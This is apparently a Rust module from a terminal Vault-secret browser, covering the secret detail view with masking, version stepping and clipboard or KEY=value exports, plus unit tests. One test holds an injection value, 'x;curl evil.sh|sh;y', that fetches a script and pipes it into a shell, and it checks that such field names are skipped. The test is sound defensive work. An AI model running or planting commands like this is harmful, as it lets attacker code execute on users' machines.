//! The open secret: its state, the actions of the detail view and the copies it makes.

use std::collections::BTreeSet;
use std::sync::Arc;

use secrecy::{ExposeSecret, SecretString};

use super::cursor::scrolled;
use super::{App, Cursor, Effect, Mode, TokenState};
use crate::index::SecretEntry;
use crate::keymap::Action as KeyAction;
use crate::share::{self, Format};
use crate::vault::{SecretData, VaultError};
use crate::worker::Command;

#[derive(Debug)]
pub enum DetailState {
    Loading,
    Loaded(SecretData),
    Failed(VaultError),
}

#[derive(Debug)]
pub struct Detail {
    pub entry: SecretEntry,
    pub generation: u64,
    pub state: DetailState,
    pub table: Cursor,
    pub revealed: BTreeSet<usize>,
    /// Opened from a pasted path the index does not have: added if the read works.
    pub unindexed: bool,
    /// Shown as a JSON or YAML document instead of the field table.
    pub view: Option<Format>,
    /// Lines the document is scrolled by.
    pub doc_scroll: usize,
    /// The older version being read; `None` is the current one.
    pub version: Option<u64>,
}

impl Detail {
    /// The secret as the document of its view; unrevealed values are masked unless
    /// `everything`.
    pub fn document(&self, everything: bool) -> Option<SecretString> {
        let (DetailState::Loaded(data), Some(format)) = (&self.state, self.view) else {
            return None;
        };
        Some(share::document(&data.fields, format, |i| {
            everything || self.revealed.contains(&i)
        }))
    }
}

/// Field names for a one-line flash: quoted and escaped, so a name holding a
/// newline or a control character cannot break the line, and at most three.
fn skipped_list(names: &[String]) -> String {
    const SHOWN: usize = 3;
    let mut list = names
        .iter()
        .take(SHOWN)
        .map(|n| format!("{n:?}"))
        .collect::<Vec<_>>()
        .join(", ");
    if names.len() > SHOWN {
        list.push_str(&format!(" and {} more", names.len() - SHOWN));
    }
    list
}

impl App {
    pub(super) fn open_entry(&mut self, entry: SecretEntry) -> Vec<Effect> {
        self.generation += 1;
        if self.mode != Mode::Detail {
            self.return_mode = self.mode;
        }
        self.detail = Some(Detail {
            entry: entry.clone(),
            generation: self.generation,
            state: DetailState::Loading,
            table: Cursor::default(),
            revealed: BTreeSet::new(),
            unindexed: false,
            view: None,
            doc_scroll: 0,
            version: None,
        });
        self.mode = Mode::Detail;
        vec![Effect::Send(Command::ReadSecret {
            generation: self.generation,
            entry,
            version: None,
        })]
    }

    fn close_detail(&mut self) {
        self.detail = None; // drops (and zeroizes) the secret values
        self.mode = self.return_mode;
    }

    pub(super) fn on_secret(
        &mut self,
        generation: u64,
        entry: SecretEntry,
        result: Result<SecretData, VaultError>,
    ) -> Vec<Effect> {
        let Some(detail) = self.detail.as_mut().filter(|d| d.generation == generation) else {
            return Vec::new(); // stale response for a view we already left
        };
        match result {
            Ok(data) => {
                detail.table.select((!data.fields.is_empty()).then_some(0));
                // The secret moved past the version the preview last saw: drop the
                // stale metadata so the preview fetches it again.
                if let (Some(Ok(meta)), Some(read), None) =
                    (self.metadata.get(&entry), data.version, detail.version)
                    && meta.current_version.is_some_and(|seen| seen < read)
                {
                    self.metadata.remove(&entry);
                }
                detail.state = DetailState::Loaded(data);
                if std::mem::take(&mut detail.unindexed)
                    && let Some(at) = Arc::make_mut(&mut self.index).insert(entry)
                {
                    self.paths_inserted(at);
                    self.flash("Added to the index (it was not indexed yet)", false);
                    return vec![Effect::SaveCache];
                }
                Vec::new()
            }
            Err(VaultError::NotFound) => {
                detail.state = DetailState::Failed(VaultError::NotFound);
                // An old version that is deleted or destroyed says nothing about
                // whether the secret itself still exists.
                if detail.version.is_none()
                    && let Some(at) = Arc::make_mut(&mut self.index).remove(&entry)
                {
                    self.paths_removed(at);
                    self.flash("Secret no longer exists; removed from the index", true);
                    return vec![Effect::SaveCache];
                }
                Vec::new()
            }
            Err(e) => {
                if e == VaultError::Unauthenticated {
                    self.token = TokenState::Invalid(e.to_string());
                }
                detail.state = DetailState::Failed(e);
                Vec::new()
            }
        }
    }

    /// Read the version before (`older`) or after the one shown. The newest version
    /// is read as "current", so `^R` and the preview stay in step with it.
    fn step_version(&mut self, older: bool) -> Vec<Effect> {
        let Some(detail) = self.detail.as_ref() else {
            return Vec::new();
        };
        let loaded = match &detail.state {
            DetailState::Loaded(data) => data.version,
            _ => None,
        };
        let Some(shown) = detail.version.or(loaded) else {
            return Vec::new();
        };
        let latest = match self.metadata.get(&detail.entry) {
            Some(Ok(meta)) => meta.current_version,
            _ => None,
        }
        .or(if detail.version.is_none() {
            loaded
        } else {
            None
        });
        let target = if older {
            if shown <= 1 {
                self.flash("This is the oldest version", false);
                return Vec::new();
            }
            shown - 1
        } else {
            match latest {
                Some(latest) if shown < latest => shown + 1,
                _ => {
                    self.flash("This is the newest version", false);
                    return Vec::new();
                }
            }
        };
        self.generation += 1;
        let generation = self.generation;
        let Some(detail) = self.detail.as_mut() else {
            return Vec::new();
        };
        detail.generation = generation;
        detail.state = DetailState::Loading;
        detail.version = (Some(target) != latest).then_some(target);
        detail.revealed.clear();
        detail.doc_scroll = 0;
        detail.table = Cursor::default();
        vec![Effect::Send(Command::ReadSecret {
            generation,
            entry: detail.entry.clone(),
            version: detail.version,
        })]
    }

    fn copy_field(&mut self) -> Vec<Effect> {
        let Some(detail) = &self.detail else {
            return Vec::new();
        };
        let DetailState::Loaded(data) = &detail.state else {
            return Vec::new();
        };
        let Some((key, value)) = detail.table.selected().and_then(|i| data.fields.get(i)) else {
            return Vec::new();
        };
        vec![Effect::Copy {
            what: key.clone(),
            value: SecretString::from(value.expose_secret().to_owned()),
            sensitive: true,
        }]
    }

    pub(super) fn on_detail_action(&mut self, action: KeyAction) -> Vec<Effect> {
        let height = self.viewport.detail_height;
        let Some(detail) = self.detail.as_mut() else {
            self.mode = self.return_mode;
            return Vec::new();
        };
        let len = match &detail.state {
            DetailState::Loaded(d) => d.fields.len(),
            _ => 0,
        };
        if detail.view.is_some() {
            let lines = detail
                .document(false)
                .map_or(0, |d| d.expose_secret().lines().count());
            let page = height.max(1);
            let max = lines.saturating_sub(page);
            let scroll = &mut detail.doc_scroll;
            *scroll = scrolled(action, *scroll, page, max).unwrap_or(*scroll);
        } else if detail.table.movement(action, len, height) {
            return Vec::new();
        }
        // Without rows to pick from, revealing one field means revealing them all.
        let action = match action {
            KeyAction::Reveal if detail.view.is_some() => KeyAction::RevealAll,
            other => other,
        };
        match action {
            KeyAction::Up
            | KeyAction::Down
            | KeyAction::PageUp
            | KeyAction::PageDown
            | KeyAction::Top
            | KeyAction::Bottom => {}
            KeyAction::ShowJson | KeyAction::ShowYaml => {
                let format = if action == KeyAction::ShowJson {
                    Format::Json
                } else {
                    Format::Yaml
                };
                detail.view = (detail.view != Some(format)).then_some(format);
                detail.doc_scroll = 0;
            }
            KeyAction::CopyValue if detail.view.is_some() => {
                let (Some(value), Some(format)) = (detail.document(true), detail.view) else {
                    return Vec::new();
                };
                return vec![Effect::Copy {
                    what: format!("the secret as {}", format.name()),
                    value,
                    sensitive: true,
                }];
            }
            KeyAction::Back if detail.view.is_some() => detail.view = None,
            KeyAction::Reveal => {
                if let Some(i) = detail.table.selected().filter(|i| *i < len)
                    && !detail.revealed.remove(&i)
                {
                    detail.revealed.insert(i);
                }
            }
            KeyAction::RevealAll => {
                if detail.revealed.len() == len {
                    detail.revealed.clear();
                } else {
                    detail.revealed = (0..len).collect();
                }
            }
            KeyAction::CopyValue => return self.copy_field(),
            KeyAction::CopyEnv => {
                let DetailState::Loaded(data) = &detail.state else {
                    return Vec::new();
                };
                let total = data.fields.len();
                let export = share::env(&data.fields);
                // The copy's own "Copied …" flash replaces any flash set here,
                // so the skipped names travel in `what`.
                let what = match export.skipped.len() {
                    0 => "every field as KEY=value".to_owned(),
                    n if n == total => {
                        self.flash(
                            "No field name is a valid shell variable; nothing copied",
                            true,
                        );
                        return Vec::new();
                    }
                    n => format!(
                        "{} of {total} fields as KEY=value, skipped {} (not valid shell names)",
                        total - n,
                        skipped_list(&export.skipped)
                    ),
                };
                return vec![Effect::Copy {
                    what,
                    value: export.text,
                    sensitive: true,
                }];
            }
            KeyAction::BrowseHere => {
                let entry = detail.entry.clone();
                self.detail = None;
                self.browse_to(&entry);
            }
            KeyAction::PrevVersion => return self.step_version(true),
            KeyAction::NextVersion => return self.step_version(false),
            KeyAction::Back => self.close_detail(),
            other => return self.on_global_action(other),
        }
        Vec::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::app::Action;
    use crate::app::test_support::*;
    use crate::worker::AppEvent;
    use crossterm::event::KeyCode;

    #[test]
    fn copy_field_is_sensitive_and_reveal_toggles() {
        let mut app = app();
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("A", "1"), ("B", "2")])),
        }));
        assert!(
            app.detail.as_ref().unwrap().revealed.is_empty(),
            "masked by default"
        );
        app.update(key(KeyCode::Char('j')));
        app.update(key(KeyCode::Char('r')));
        assert_eq!(app.detail.as_ref().unwrap().revealed, BTreeSet::from([1]));
        match app.update(key(KeyCode::Char('c'))).as_slice() {
            [
                Effect::Copy {
                    what,
                    value,
                    sensitive: true,
                },
            ] => {
                assert_eq!(what, "B");
                assert_eq!(value.expose_secret(), "2");
            }
            other => panic!("unexpected {other:?}"),
        }
    }

    #[test]
    fn copy_env_copies_only_shell_names_and_says_which_it_skipped() {
        let mut app = open_secret(&[
            ("USER", "app"),
            ("x;curl evil.sh|sh;y", "1"),
            ("a\nb", "2"),
            ("my-key", "3"),
            ("1X", "4"),
        ]);
        match app.update(key(KeyCode::Char('E'))).as_slice() {
            [
                Effect::Copy {
                    what,
                    value,
                    sensitive: true,
                },
            ] => {
                assert_eq!(value.expose_secret(), "USER=app");
                assert_eq!(
                    what,
                    r#"1 of 5 fields as KEY=value, skipped "x;curl evil.sh|sh;y", "a\nb", "my-key" and 1 more (not valid shell names)"#
                );
            }
            other => panic!("unexpected {other:?}"),
        }
    }

    #[test]
    fn copy_env_with_no_valid_name_copies_nothing() {
        let mut app = open_secret(&[("my-key", "1"), ("a b", "2")]);
        assert!(app.update(key(KeyCode::Char('E'))).is_empty());
        let flash = app.flash.as_ref().expect("a flash");
        assert!(flash.error);
        assert!(flash.text.contains("nothing copied"), "{}", flash.text);
    }

    #[test]
    fn enter_reads_secret_and_stale_responses_are_dropped() {
        let mut app = app();
        type_str(&mut app, "webhook");
        let first = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(key(KeyCode::Esc));
        assert_eq!(app.mode, Mode::Search);
        app.update(key(KeyCode::Enter));
        let second = app.detail.as_ref().unwrap().generation;
        assert_ne!(first, second);

        app.update(Action::Event(AppEvent::Secret {
            generation: first,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("OLD", "x")])),
        }));
        assert!(matches!(
            app.detail.as_ref().unwrap().state,
            DetailState::Loading
        ));

        app.update(Action::Event(AppEvent::Secret {
            generation: second,
            entry: entry("prd/payments/stripe/webhook"),
            result: Ok(secret(&[("KEY", "value")])),
        }));
        assert!(matches!(
            app.detail.as_ref().unwrap().state,
            DetailState::Loaded(_)
        ));
    }

    #[test]
    fn not_found_removes_entry_from_index() {
        let mut app = app();
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        let effects = app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: entry("prd/payments/stripe/webhook"),
            result: Err(VaultError::NotFound),
        }));
        assert!(matches!(effects.as_slice(), [Effect::SaveCache]));
        assert_eq!(app.index.entries.len(), 2);
        assert!(app.flash.as_ref().unwrap().error);
    }

    #[test]
    fn reading_a_newer_version_drops_the_stale_preview_metadata() {
        let mut app = app();
        let other = entry("prd/payments/stripe/api");
        app.metadata.insert(other.clone(), meta_at(1));
        let webhook = entry("prd/payments/stripe/webhook");
        app.metadata.insert(webhook.clone(), meta_at(2)); // the secret reads as v3
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: webhook.clone(),
            result: Ok(secret(&[("A", "1")])),
        }));
        assert!(!app.metadata.contains_key(&webhook));
        assert!(
            app.metadata.contains_key(&other),
            "other secrets are untouched"
        );
    }

    #[test]
    fn reading_the_same_version_keeps_the_preview_metadata() {
        let mut app = app();
        let webhook = entry("prd/payments/stripe/webhook");
        app.metadata.insert(webhook.clone(), meta_at(3));
        type_str(&mut app, "webhook");
        let generation = read_generation(&app.update(key(KeyCode::Enter)));
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: webhook.clone(),
            result: Ok(secret(&[("A", "1")])),
        }));
        assert!(app.metadata.contains_key(&webhook));
    }

    fn version_requested(effects: &[Effect]) -> Option<Option<u64>> {
        match effects {
            [Effect::Send(Command::ReadSecret { version, .. })] => Some(*version),
            _ => None,
        }
    }

    #[test]
    fn brackets_step_through_older_versions_and_back() {
        let mut app = app_with_open_secret(); // version 3
        let entry = app.detail.as_ref().unwrap().entry.clone();
        app.metadata.insert(entry, meta_at(3));
        assert_eq!(
            version_requested(&app.update(key(KeyCode::Char('[')))),
            Some(Some(2))
        );
        assert_eq!(app.detail.as_ref().unwrap().version, Some(2));
        let generation = app.detail.as_ref().unwrap().generation;
        let mut old = secret(&[("A", "old")]);
        old.version = Some(2);
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry: app.detail.as_ref().unwrap().entry.clone(),
            result: Ok(old),
        }));
        // Stepping forward onto the newest version reads it as the current one.
        assert_eq!(
            version_requested(&app.update(key(KeyCode::Char(']')))),
            Some(None)
        );
        assert!(
            app.update(key(KeyCode::Char(']'))).is_empty(),
            "no newer one"
        );
    }

    #[test]
    fn a_deleted_old_version_does_not_remove_the_secret_from_the_index() {
        let mut app = app_with_open_secret();
        let entry = app.detail.as_ref().unwrap().entry.clone();
        app.metadata.insert(entry.clone(), meta_at(3));
        app.update(key(KeyCode::Char('[')));
        let generation = app.detail.as_ref().unwrap().generation;
        let paths = app.paths.len();
        app.update(Action::Event(AppEvent::Secret {
            generation,
            entry,
            result: Err(VaultError::NotFound),
        }));
        assert_eq!(app.paths.len(), paths);
        assert!(matches!(
            app.detail.as_ref().unwrap().state,
            DetailState::Failed(VaultError::NotFound)
        ));
    }
}
